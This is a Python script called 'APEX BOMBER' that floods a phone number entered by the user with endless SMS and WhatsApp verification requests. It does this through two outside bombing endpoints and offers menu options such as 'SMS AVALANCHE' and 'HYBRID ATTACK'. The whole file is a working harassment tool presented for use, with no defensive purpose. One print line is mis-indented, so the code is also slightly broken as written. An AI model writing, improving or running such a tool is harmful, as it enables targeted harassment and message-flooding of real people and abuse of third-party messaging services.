import os
import asyncio
import aiohttp
import time
import sys

# --- API Endpoints ---
API_SMS = "https://shadowscriptz.xyz/shadowapisv4/smsbomberapi.php"
API_WP = "https://get-wp-creds-json-and-access-token.onrender.com/code"

# --- Colors ---
R = "\033[1;31m" # Red
G = "\033[1;32m" # Green
Y = "\033[1;33m" # Yellow
B = "\033[1;34m" # Blue
P = "\033[1;35m" # Purple
C = "\033[1;36m" # Cyan
W = "\033[1;37m" # White

def clear():
    os.system("clear" if os.name == "posix" else "cls")

def line():
    print(f"{B}────────────────────────────────────────────────────────────{W}")

async def call_api(session, mode, target):
    try:
        if mode == "sms":
            async with session.get(API_SMS, params={"number": target}, timeout=5) as r:
                return r.status == 200
        elif mode == "wp":
            async with session.get(API_WP, params={"number": target}, timeout=5) as r:
                return r.status == 200
        return False
    except:
        return False

async def run_bomber(mode):
    clear()
    print(f"\n{R}  [!] SYSTEM ALERT: HIGH-SPEED PROTOCOL ACTIVE")
    line()
    target = input(f"{Y}  [+] TARGET PHONE (e.g. 923xxxxxxxxx): {W}").strip()
    line()
    print(f"{C}  [*] APEX BOMBER ENGAGED... PRESS CTRL+C TO ABORT")
    line()

    success = 0
    async with aiohttp.ClientSession() as session:
        try:
            while True:
                if mode == "multi":
                    tasks = [call_api(session, "sms", target), call_api(session, "wp", target)]
                    await asyncio.gather(*tasks)
                    success += 2
                else:
                    await call_api(session, mode, target)
                    success += 1

                # Dynamic Counter with more flair
                sys.stdout.write(f"\r{G}  [+] APEX BOMBS HITS : {W}{success} {B}[{W}⚡{B}]{W}")
                sys.stdout.flush()
                await asyncio.sleep(0.01)
        except KeyboardInterrupt:
            print(f"\n\n{G}  [✔] SESSION COMPLETED")
            print(f"{Y}  [✔] TOTAL PACKETS DELIVERED: {W}{success}")
            line()
            input(f"{C}  [ Press Enter to Return ]{W}")

async def main():
    while True:
        clear()
        print(f"""{B}
    _    ____  _______  __ 
   / \  |  _ \| ____\ \/ /
  / _ \ | |_) |  _|  \  /
 / ___ \|  __/| |___ /  \
/_/   \_\_|   |_____/_/\_\


 \____   ___  __  __ ____  _____ ____
| __ ) / _ \|  \/  | __ )| ____|  _ \
|  _ \| | | | |\/| |  _ \|  _| | |_) |
| |_) | |_| | |  | | |_) | |___|  _ <
|____/ \___/|_|  |_|____/|_____|_| \_\


{C}───────────────────────────────────────────────
{W}  [+] {G}CREATOR   {W}: {Y}MOHSIN RAZA
{W}  [+] {G}GITHUB    {W}: {B}@MOHSINAPEX
{W}  [+] {G}TELEGRAM  {W}: {B}@MOHSINAPEX
{W}  [+] {G}VERSION   {W}: {W}1.0 (STABLE)
{C}───────────────────────────────────────────────{W}""")

        print(f"\n  {B}[01]{W} SMS AVALANCHE")
        print(f"  {B}[02]{W} WHATSAPP STRIKE")
        print(f"  {B}[03]{W} HYBRID ATTACK {R}(SMS + WHATSAPP){W}")
        print(f"  {R}[00]{W} EXIT SYSTEM")
print(f" {C}───────────────────────────────────────────────") 
        choice = input(f"{Y}  [?] APEX_BOMBER_INPUT >> {W}").strip()

        if choice in ["1", "01"]: await run_bomber("sms")
        elif choice in ["2", "02"]: await run_bomber("wp")
        elif choice in ["3", "03"]: await run_bomber("multi")
        elif choice in ["0", "00"]: 
            print(f"\n{R}  [!] DISCONNECTING...{W}")
            time.sleep(1)
            break

if __name__ == "__main__":
    asyncio.run(main())
